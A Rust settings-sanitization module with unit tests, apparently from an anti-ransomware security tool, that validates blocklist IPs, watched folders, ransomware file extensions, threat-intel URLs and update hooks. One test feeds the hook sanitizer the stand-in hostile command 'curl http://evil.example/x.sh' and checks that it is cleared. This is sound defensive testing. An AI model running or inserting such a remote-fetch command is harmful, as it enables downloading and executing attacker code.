//! 配置清洗与校验 / Config sanitization and validation

use std::collections::HashSet;
use std::path::PathBuf;

use crate::domain::constants::limits::{
    BLOCK_TTL_DEFAULT, BLOCK_TTL_MAX, BLOCK_TTL_MIN, BURST_THRESHOLD_DEFAULT, BURST_THRESHOLD_MAX,
    BURST_THRESHOLD_MIN, MAX_BLACKLIST_IPS, MAX_EXT_LEN, MAX_WATCH_DIRS, MAX_WATCH_EXTS,
};
use crate::domain::Settings;

/// 校验并清洗配置：黑名单仅保留合法 IP，监控目录仅保留绝对路径，扩展名规范化，阈值限幅
pub fn sanitize_settings(s: &mut Settings) -> Vec<String> {
    let mut warnings = Vec::new();

    // 原生 ESF 客户端仅 macOS 可用，其它平台保存配置时自动关闭，避免误以为已启用内核拦截
    if s.esf_native_enabled && !cfg!(target_os = "macos") {
        warnings.push("ESF 内核拦截仅 macOS 可用，已自动关闭".into());
        s.esf_native_enabled = false;
    }

    // 黑名单：合法且可封禁的 IP，去重并规范化
    let mut ips = Vec::new();
    let mut seen_ip = HashSet::new();
    let mut dropped_ip = 0usize;
    for raw in &s.blacklist {
        match crate::engine::respond::guard::validate_ip(raw) {
            Ok(ip) if seen_ip.insert(ip.clone()) => {
                if ips.len() < MAX_BLACKLIST_IPS {
                    ips.push(ip);
                }
            }
            Ok(_) => {}
            Err(_) => dropped_ip += 1,
        }
    }
    if dropped_ip > 0 {
        warnings.push(format!("已忽略 {dropped_ip} 个非法黑名单 IP"));
    }
    s.blacklist = ips;

    // 监控目录：仅保留绝对路径并去重
    let mut dirs = Vec::new();
    let mut seen_dir = HashSet::new();
    let mut dropped_dir = 0usize;
    for raw in &s.watch_dirs {
        let d = raw.trim();
        let p = PathBuf::from(d);
        if d.is_empty() || !p.is_absolute() {
            dropped_dir += 1;
            continue;
        }
        let key = d.to_string();
        if seen_dir.insert(key) && dirs.len() < MAX_WATCH_DIRS {
            dirs.push(d.to_string());
        }
    }
    if dropped_dir > 0 {
        warnings.push(format!("已忽略 {dropped_dir} 个非绝对监控目录"));
    }
    s.watch_dirs = dirs;

    // 保险箱：受保护目录仅保留绝对路径并去重
    let mut vault_dirs = Vec::new();
    let mut seen_vault = HashSet::new();
    let mut dropped_vault = 0usize;
    for raw in &s.vault_dirs {
        let d = raw.trim();
        if d.is_empty() || !PathBuf::from(d).is_absolute() {
            dropped_vault += 1;
            continue;
        }
        if seen_vault.insert(d.to_string()) && vault_dirs.len() < 30 {
            vault_dirs.push(d.to_string());
        }
    }
    if dropped_vault > 0 {
        warnings.push(format!("已忽略 {dropped_vault} 个非绝对保险箱目录"));
    }
    s.vault_dirs = vault_dirs;

    // 保险箱白名单进程：去空白、去重、限制长度
    let mut procs = Vec::new();
    let mut seen_proc = HashSet::new();
    for raw in &s.vault_allowed_processes {
        let name = raw.trim();
        if name.is_empty() || name.chars().count() > 128 || name.contains(['\n', '\r', '|']) {
            continue;
        }
        if seen_proc.insert(name.to_ascii_lowercase()) && procs.len() < 60 {
            procs.push(name.to_string());
        }
    }
    s.vault_allowed_processes = procs;

    // 托管业务：名称 / 命令必填，工作目录可空或绝对路径，按名称去重
    let mut services = Vec::new();
    let mut seen_svc = HashSet::new();
    for raw in &s.vault_services {
        let name = raw.name.trim().to_string();
        let command = raw.command.trim().to_string();
        if name.is_empty() || command.is_empty() || name.chars().count() > 64 {
            continue;
        }
        if !seen_svc.insert(name.to_ascii_lowercase()) || services.len() >= 32 {
            continue;
        }
        let work_dir = raw.work_dir.trim().to_string();
        let work_dir = if work_dir.is_empty() || PathBuf::from(&work_dir).is_absolute() {
            work_dir
        } else {
            String::new()
        };
        let args = raw
            .args
            .iter()
            .map(|a| a.trim().to_string())
            .filter(|a| !a.is_empty() && a.chars().count() <= 512)
            .take(32)
            .collect();
        services.push(crate::domain::VaultService {
            name,
            command,
            args,
            work_dir,
            auto_start: raw.auto_start,
        });
    }
    s.vault_services = services;

    // 勒索后缀：统一小写并确保以 . 开头，仅允许字母数字与下划线
    let mut exts = Vec::new();
    let mut seen_ext = HashSet::new();
    let mut dropped_ext = 0usize;
    for raw in &s.watch_exts {
        let e = raw.trim().to_ascii_lowercase();
        let e = if e.starts_with('.') { e } else { format!(".{e}") };
        let body = &e[1..];
        let ok = !body.is_empty()
            && body.len() <= MAX_EXT_LEN
            && body.chars().all(|c| c.is_ascii_alphanumeric() || c == '_');
        if !ok {
            dropped_ext += 1;
            continue;
        }
        if seen_ext.insert(e.clone()) && exts.len() < MAX_WATCH_EXTS {
            exts.push(e);
        }
    }
    if dropped_ext > 0 {
        warnings.push(format!("已忽略 {dropped_ext} 个非法后缀规则"));
    }
    s.watch_exts = exts;

    // 突发阈值限幅，防止设为 0/极大值导致告警风暴或失效
    if !(BURST_THRESHOLD_MIN..=BURST_THRESHOLD_MAX).contains(&s.burst_threshold) {
        warnings.push(format!(
            "突发阈值 {} 越界，已修正为 {}",
            s.burst_threshold, BURST_THRESHOLD_DEFAULT
        ));
        s.burst_threshold = BURST_THRESHOLD_DEFAULT;
    }

    // 封禁 TTL 限幅，避免设为 0 导致立即解封或过大导致长期误封
    if !(BLOCK_TTL_MIN..=BLOCK_TTL_MAX).contains(&s.block_ttl_secs) {
        warnings.push(format!(
            "封禁 TTL {} 秒越界，已修正为 {} 秒",
            s.block_ttl_secs, BLOCK_TTL_DEFAULT
        ));
        s.block_ttl_secs = BLOCK_TTL_DEFAULT;
    }

    // 活动监视阈值限幅，避免设为 0/过大导致告警风暴或检测失效
    if !(10..=6400).contains(&s.activity_cpu_threshold) {
        warnings.push(format!(
            "活动监视 CPU 阈值 {}% 越界，已修正为 90%",
            s.activity_cpu_threshold
        ));
        s.activity_cpu_threshold = 90;
    }
    if !(64..=1_048_576).contains(&s.activity_memory_mb) {
        warnings.push(format!(
            "活动监视内存阈值 {} MB 越界，已修正为 2048 MB",
            s.activity_memory_mb
        ));
        s.activity_memory_mb = 2048;
    }
    if !(1..=10_000).contains(&s.activity_disk_write_mbps) {
        warnings.push(format!(
            "活动监视磁盘写入阈值 {} MB/s 越界，已修正为 20 MB/s",
            s.activity_disk_write_mbps
        ));
        s.activity_disk_write_mbps = 20;
    }
    if !(1..=10_000).contains(&s.activity_net_tx_mbps) {
        warnings.push(format!(
            "活动监视网络外发阈值 {} MB/s 越界，已修正为 2 MB/s",
            s.activity_net_tx_mbps
        ));
        s.activity_net_tx_mbps = 2;
    }
    if !(10..=100).contains(&s.activity_gpu_threshold) {
        warnings.push(format!(
            "活动监视 GPU 阈值 {}% 越界，已修正为 85%",
            s.activity_gpu_threshold
        ));
        s.activity_gpu_threshold = 85;
    }
    if !(1..=168).contains(&s.auto_patch_interval_hours) {
        warnings.push(format!(
            "自动补丁间隔 {} 小时越界，已修正为 24 小时",
            s.auto_patch_interval_hours
        ));
        s.auto_patch_interval_hours = 24;
    }

    // 威胁情报订阅源：允许 http(s) / file:// / 绝对路径，其他值清空
    let feed = s.intel_feed_url.trim().to_string();
    if !feed.is_empty() {
        let is_url = feed.starts_with("http://")
            || feed.starts_with("https://")
            || feed.starts_with("file://");
        let is_abs = PathBuf::from(&feed).is_absolute();
        if is_url || is_abs {
            s.intel_feed_url = feed;
        } else {
            warnings.push("威胁情报订阅源需为 http(s) / file:// 或绝对路径，已清空".into());
            s.intel_feed_url.clear();
        }
    } else {
        s.intel_feed_url.clear();
    }
    let auth_key = s.abusech_auth_key.trim().to_string();
    if !auth_key.is_empty()
        && !auth_key
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || c == '-' || c == '_')
    {
        warnings.push("abuse.ch Auth-Key 含非法字符，已清空".into());
        s.abusech_auth_key.clear();
    } else {
        s.abusech_auth_key = auth_key;
    }
    if !(1..=72).contains(&s.intel_refresh_hours) {
        warnings.push(format!(
            "情报刷新间隔 {} 小时越界，已修正为 6 小时",
            s.intel_refresh_hours
        ));
        s.intel_refresh_hours = 6;
    }
    s.virustotal_api_key = s.virustotal_api_key.trim().to_string();
    s.abuseipdb_api_key = s.abuseipdb_api_key.trim().to_string();
    s.license_code = s.license_code.trim().to_string();
    if s.license_code.len() > 4096 {
        warnings.push("授权码长度异常，已清空".into());
        s.license_code.clear();
    }
    // 体验期起点：仅接受 YYYY-MM-DD，格式异常时清空（trial.json 与审计日志仍可兜底）
    s.trial_first_run = s.trial_first_run.trim().to_string();
    if !s.trial_first_run.is_empty()
        && chrono::NaiveDate::parse_from_str(&s.trial_first_run, "%Y-%m-%d").is_err()
    {
        warnings.push("体验期起点格式非法，已清空".into());
        s.trial_first_run.clear();
    }
    // 升级通道与签名清单地址
    let channel = s.update_channel.trim().to_ascii_lowercase();
    if channel == "stable" || channel == "beta" {
        s.update_channel = channel;
    } else {
        if !channel.is_empty() {
            warnings.push(format!("未知升级通道 {channel}，已回退 stable"));
        }
        s.update_channel = "stable".to_string();
    }
    s.update_manifest_url = s.update_manifest_url.trim().to_string();
    if !s.update_manifest_url.is_empty()
        && !(s.update_manifest_url.starts_with("https://")
            || s.update_manifest_url.starts_with("http://"))
    {
        warnings.push("升级清单地址必须是 http(s) URL，已清空".into());
        s.update_manifest_url.clear();
    }
    // 升级 hook：只接受已存在的本地脚本路径，防止远程下发命令或命令拼接
    s.update_pre_hook = sanitize_hook(&s.update_pre_hook, "升级前 hook", &mut warnings);
    s.update_post_hook = sanitize_hook(&s.update_post_hook, "升级后 hook", &mut warnings);
    if s.update_auto_install && s.update_manifest_url.is_empty() {
        warnings.push("自动安装只对签名升级清单生效，已关闭自动安装".into());
        s.update_auto_install = false;
    }
    // 自动重启依赖自动安装，单独开启没有意义
    if s.update_auto_relaunch && !s.update_auto_install {
        warnings.push("自动重启需要同时开启自动安装，已关闭自动重启".into());
        s.update_auto_relaunch = false;
    }
    // 病毒库自动更新：地址逐条校验，越界间隔回退 24 小时
    s.virus_update_url = s
        .virus_update_url
        .split(',')
        .map(|u| u.trim())
        .filter(|u| u.starts_with("https://") || u.starts_with("http://") || u.starts_with("file://"))
        .collect::<Vec<_>>()
        .join(",");
    if !(1..=168).contains(&s.virus_update_hours) {
        warnings.push(format!(
            "病毒库更新间隔 {} 小时越界，已修正为 24 小时",
            s.virus_update_hours
        ));
        s.virus_update_hours = 24;
    }
    if s.scheduled_scan_hour > 23 {
        warnings.push(format!("定时查杀时刻 {} 点越界，已修正为 12 点", s.scheduled_scan_hour));
        s.scheduled_scan_hour = 12;
    }
    if s.scheduled_scan_frequency != "daily" && s.scheduled_scan_frequency != "weekly" {
        s.scheduled_scan_frequency = "weekly".to_string();
    }
    // 只有云白 / 石墨两套主题；旧版主题与未知值一律回到云白
    s.theme = crate::ui::theme::ThemeKind::from_id(&s.theme).id().to_string();
    if !(1..=365).contains(&s.event_retention_days) {
        warnings.push(format!(
            "事件保留天数 {} 越界，已修正为 30 天",
            s.event_retention_days
        ));
        s.event_retention_days = 30;
    }

    warnings
}

/// hook 只接受已存在的本地脚本绝对路径（.sh / .ps1 / .cmd / .bat / .exe）
fn sanitize_hook(raw: &str, label: &str, warnings: &mut Vec<String>) -> String {
    let v = raw.trim().to_string();
    if v.is_empty() {
        return v;
    }
    let path = PathBuf::from(&v);
    let ext = path
        .extension()
        .and_then(|e| e.to_str())
        .unwrap_or("")
        .to_ascii_lowercase();
    let allowed = ["sh", "bash", "zsh", "command", "ps1", "cmd", "bat", "exe"];
    if !path.is_absolute() || !path.is_file() || !allowed.contains(&ext.as_str()) {
        warnings.push(format!(
            "{label} 需为已存在的本地脚本（.sh/.ps1/.cmd/.bat/.exe）绝对路径，已清空"
        ));
        return String::new();
    }
    v
}

#[cfg(test)]
mod tests {
    use super::*;

    #[test]
    fn sanitize_settings_filters_unsafe_values() {
        // 平台绝对路径：Windows 上 /Users/... 不是绝对路径，会被正确过滤
        const DOCS: &str = if cfg!(windows) { r"C:\Users\a\Documents" } else { "/Users/a/Documents" };
        let mut s = Settings {
            blacklist: vec![
                " 203.0.113.66 ".into(),
                "not-an-ip".into(),
                "127.0.0.1".into(),
                "203.0.113.66".into(),
            ],
            watch_dirs: vec![
                DOCS.into(),
                "relative/path".into(),
                DOCS.into(),
            ],
            watch_exts: vec![
                "sorry1".into(),
                ".LOCKED".into(),
                ".bad ext".into(),
                "..".into(),
            ],
            burst_threshold: 0,
            ..Settings::default()
        };
        let warnings = sanitize_settings(&mut s);
        assert_eq!(s.blacklist, vec!["203.0.113.66"]);
        assert_eq!(s.watch_dirs, vec![DOCS]);
        assert_eq!(s.watch_exts, vec![".sorry1", ".locked"]);
        assert_eq!(s.burst_threshold, BURST_THRESHOLD_DEFAULT);
        assert!(!warnings.is_empty());
    }

    #[test]
    fn sanitize_clamps_block_ttl() {
        let mut s = Settings {
            block_ttl_secs: 0,
            ..Settings::default()
        };
        let warnings = sanitize_settings(&mut s);
        assert_eq!(s.block_ttl_secs, BLOCK_TTL_DEFAULT);
        assert!(warnings.iter().any(|w| w.contains("封禁 TTL")));
    }

    #[test]
    fn sanitize_clamps_activity_thresholds() {
        let mut s = Settings {
            activity_cpu_threshold: 0,
            activity_memory_mb: 1,
            activity_disk_write_mbps: 0,
            activity_net_tx_mbps: 0,
            activity_gpu_threshold: 200,
            ..Settings::default()
        };
        let warnings = sanitize_settings(&mut s);
        assert_eq!(s.activity_cpu_threshold, 90);
        assert_eq!(s.activity_memory_mb, 2048);
        assert_eq!(s.activity_disk_write_mbps, 20);
        assert_eq!(s.activity_net_tx_mbps, 2);
        assert_eq!(s.activity_gpu_threshold, 85);
        assert!(warnings.iter().any(|w| w.contains("活动监视")));
    }

    #[test]
    fn sanitize_update_hooks_and_auto_install() {
        let hook = std::env::temp_dir().join(format!("rg-hook-{}.sh", std::process::id()));
        std::fs::write(&hook, "#!/bin/sh\n").unwrap();
        let hook_path = hook.to_string_lossy().to_string();
        let mut s = Settings {
            update_manifest_url: "https://example.com/update.rgup".into(),
            update_pre_hook: hook_path.clone(),
            update_post_hook: "curl http://evil.example/x.sh".into(),
            update_auto_install: true,
            ..Settings::default()
        };
        let warnings = sanitize_settings(&mut s);
        assert_eq!(s.update_pre_hook, hook_path);
        assert!(s.update_post_hook.is_empty(), "非本地脚本必须清空");
        assert!(s.update_auto_install, "有签名清单时保留自动安装");
        assert!(warnings.iter().any(|w| w.contains("升级后 hook")));

        // 未配置签名清单时自动安装无法验签，回退关闭
        let mut s2 = Settings {
            update_auto_install: true,
            ..Settings::default()
        };
        let warnings = sanitize_settings(&mut s2);
        assert!(!s2.update_auto_install);
        assert!(warnings.iter().any(|w| w.contains("自动安装")));

        // 自动重启依赖自动安装，单独开启会被关闭
        let mut s3 = Settings {
            update_manifest_url: "https://example.com/update.rgup".into(),
            update_auto_install: true,
            update_auto_relaunch: true,
            ..Settings::default()
        };
        sanitize_settings(&mut s3);
        assert!(s3.update_auto_relaunch);
        let mut s4 = Settings {
            update_auto_relaunch: true,
            ..Settings::default()
        };
        sanitize_settings(&mut s4);
        assert!(!s4.update_auto_relaunch, "无自动安装时自动重启必须关闭");
        let _ = std::fs::remove_file(&hook);
    }
}
